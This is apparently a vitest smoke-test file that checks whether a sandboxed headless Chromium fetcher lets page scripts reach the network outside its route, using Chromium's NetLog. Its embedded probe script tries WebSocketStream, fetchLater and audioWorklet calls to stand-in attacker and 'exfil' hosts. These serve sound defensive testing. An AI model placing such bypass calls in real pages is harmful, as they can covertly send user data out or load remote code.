import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { createBrowserFetch, LAUNCH_ARGS, UNREACHABLE_PROXY } from '../src/sources/browser.js';
import type { FetchOptions, fetchPage } from '../src/sources/fetch.js';

// Smoke tests against a real Chromium. They need the optional `playwright` package and a downloaded Chromium
// (`npx playwright install chromium`), so they are skipped where either is missing (CI installs no browser). Set
// SBI_PLAYWRIGHT to a path or module name to use a playwright that is not installed here. Nothing leaves the machine:
// the pages are answered by the route, and everything else is meant to fail before a socket is opened.
// What they check is read from Chromium's own NetLog (`--log-net-log`), not from Playwright.

interface RealBrowser {
  newContext(options?: Record<string, unknown>): Promise<{
    route(url: string, handler: (route: { fulfill(r: { status: number; contentType: string; body: string }): Promise<void> }) => Promise<void>): Promise<void>;
    newPage(): Promise<{ goto(url: string): Promise<unknown>; evaluate(script: string): Promise<unknown> }>;
  }>;
  close(): Promise<void>;
}
interface RealChromium {
  launch(options: { headless: boolean; proxy?: { server: string }; args?: string[] }): Promise<RealBrowser>;
}

async function findChromium(): Promise<RealChromium | undefined> {
  try {
    const loaded = (await import(process.env['SBI_PLAYWRIGHT'] ?? 'playwright')) as { chromium?: RealChromium; default?: { chromium?: RealChromium } };
    const chromium = loaded.chromium ?? loaded.default?.chromium;
    if (!chromium) return undefined;
    // The browser has to start: a package without its download (`npx playwright install chromium`) throws here.
    await (await chromium.launch({ headless: true })).close();
    return chromium;
  } catch {
    return undefined;
  }
}
const chromium = await findChromium();

/** Page APIs that Chromium was observed to let open requests the route never sees (docs/providers.md). */
const PROBE = `
  const r = [];
  const attempt = (name, run) => { try { run(); r.push(name + ':called'); } catch (e) { r.push(name + ':' + e.name); } };
  attempt('wss', () => new WebSocketStream('wss://ws.attacker.example:4443/s'));
  attempt('fetchLater', () => fetchLater('https://exfil.attacker.example:8443/later', { activateAfter: 0 }));
  attempt('audioWorklet', () => new AudioContext().audioWorklet.addModule('https://aw.attacker.example/aw.js').catch(() => {}));
  attempt('fetch', () => fetch('http://192.168.1.1/x').catch(() => {}));
  window.probe = r;
`;
const PAGE = `<!doctype html><html><body><p>${'Words that only appear once the scripts have run. '.repeat(8)}</p><script>${PROBE}document.body.append(window.probe.join(','));</script></body></html>`;

interface NetLog {
  requestUrls: string[];
  tcpConnects: number;
  udpConnectAddresses: string[];
  resolverHosts: string[];
}

function readNetLog(path: string): NetLog {
  const log = JSON.parse(readFileSync(path, 'utf8')) as { constants: { logEventTypes: Record<string, number> }; events: Array<{ type: number; params?: Record<string, unknown> }> };
  const names = new Map(Object.entries(log.constants.logEventTypes).map(([name, id]) => [id, name]));
  const out: NetLog = { requestUrls: [], tcpConnects: 0, udpConnectAddresses: [], resolverHosts: [] };
  for (const event of log.events) {
    const type = names.get(event.type);
    const params = event.params ?? {};
    if (type === 'URL_REQUEST_START_JOB' && typeof params['url'] === 'string') out.requestUrls.push(params['url']);
    if ((type === 'TCP_CONNECT' || type === 'TCP_CONNECT_ATTEMPT') && ('address' in params || 'address_list' in params)) out.tcpConnects += 1;
    if (type === 'UDP_CONNECT' && typeof params['address'] === 'string') out.udpConnectAddresses.push(params['address']);
    if (type === 'HOST_RESOLVER_MANAGER_REQUEST' && typeof params['host'] === 'string') out.resolverHosts.push(params['host']);
  }
  return out;
}

/** Chromium's own address-family probe (HOST_RESOLVER_MANAGER_IPV6_REACHABILITY_CHECK): a UDP connect sends no packet. */
const IPV6_REACHABILITY_PROBE = '[2001:4860:4860::8888]:443';

function expectNothingLeftTheBrowser(net: NetLog): void {
  // No TCP connection was attempted, not even to the proxy.
  expect(net.tcpConnects).toBe(0);
  expect(net.udpConnectAddresses.filter((a) => a !== IPV6_REACHABILITY_PROBE)).toEqual([]);
  // Every name that reached the resolver had been mapped to NOTFOUND first: no DNS query for a page-chosen host.
  expect(net.resolverHosts.length).toBeGreaterThan(0);
  for (const host of net.resolverHosts) expect(host.toLowerCase(), host).toContain('notfound');
}

describe.skipIf(!chromium)('real Chromium: nothing reaches the network except through the route', () => {
  let dir: string;
  beforeAll(() => {
    dir = mkdtempSync(join(tmpdir(), 'sbi-real-'));
  });
  afterAll(() => rmSync(dir, { recursive: true, force: true }));

  const withNetLog = (path: string): RealChromium => ({
    launch: (options) => chromium!.launch({ ...options, args: [...(options.args ?? []), `--log-net-log=${path}`, '--net-log-capture-mode=Everything'] }),
  });

  it('the page APIs that bypass the route are unusable, and the browser makes no request the route did not see', { timeout: 90_000 }, async () => {
    const netLog = join(dir, 'whole-module.json');
    const seen: string[] = [];
    const fetchImpl = (async (input: string | URL) => {
      seen.push(String(input));
      return new Response(PAGE, { status: 200, headers: { 'content-type': 'text/html' } });
    }) as typeof fetch;
    const thin = { url: 'https://spa.example/', finalUrl: 'https://spa.example/', status: 200, title: '', text: '', links: [], fetchedAt: 'now', fromCache: false, empty: true, thin: true };
    const browserFetch = createBrowserFetch((async () => thin) as unknown as typeof fetchPage, { loadPlaywright: async () => ({ chromium: withNetLog(netLog) }), fetchImpl });
    const options = { cache: { put: () => undefined }, userAgent: 'someone-built-it/test', timeoutMs: 20_000, maxBytes: 1_000_000, robotsCache: new Map() } as unknown as FetchOptions;
    const page = await browserFetch('https://spa.example/', options);
    await new Promise((resolve) => setTimeout(resolve, 1500));
    await browserFetch.close();

    expect(browserFetch.notes()).toEqual([]);
    // The init script removed every API the page tried (a missing one is a ReferenceError or a TypeError, never a request).
    expect(page.text).toMatch(/wss:(Type|Reference)Error,fetchLater:(Type|Reference)Error,audioWorklet:TypeError,fetch:called/);
    const net = readNetLog(netLog);
    expect(net.requestUrls.filter((url) => !seen.includes(url))).toEqual([]);
  });

  it('with no init script at all, a request the route misses fails before any socket or DNS query', { timeout: 90_000 }, async () => {
    const netLog = join(dir, 'launch-only.json');
    const browser = await withNetLog(netLog).launch({ headless: true, proxy: { server: UNREACHABLE_PROXY }, args: LAUNCH_ARGS });
    try {
      const context = await browser.newContext();
      // A secure context, as fetchLater needs one. This page is answered by the route; the probe's own requests are not.
      await context.route('https://spa.example/', (route) => route.fulfill({ status: 200, contentType: 'text/html', body: PAGE }));
      const page = await context.newPage();
      await page.goto('https://spa.example/');
      // The probe would be vacuous if the APIs were missing (a ReferenceError) in the installed Chromium; the init script
      // is what is missing here, so each one that exists is called.
      expect(await page.evaluate('window.probe')).toContain('fetch:called');
      await new Promise((resolve) => setTimeout(resolve, 2000));
    } finally {
      await browser.close();
    }
    const net = readNetLog(netLog);
    // The probe's requests reached the network stack (the resolver saw them) and every one stopped there.
    expectNothingLeftTheBrowser(net);
  });
});
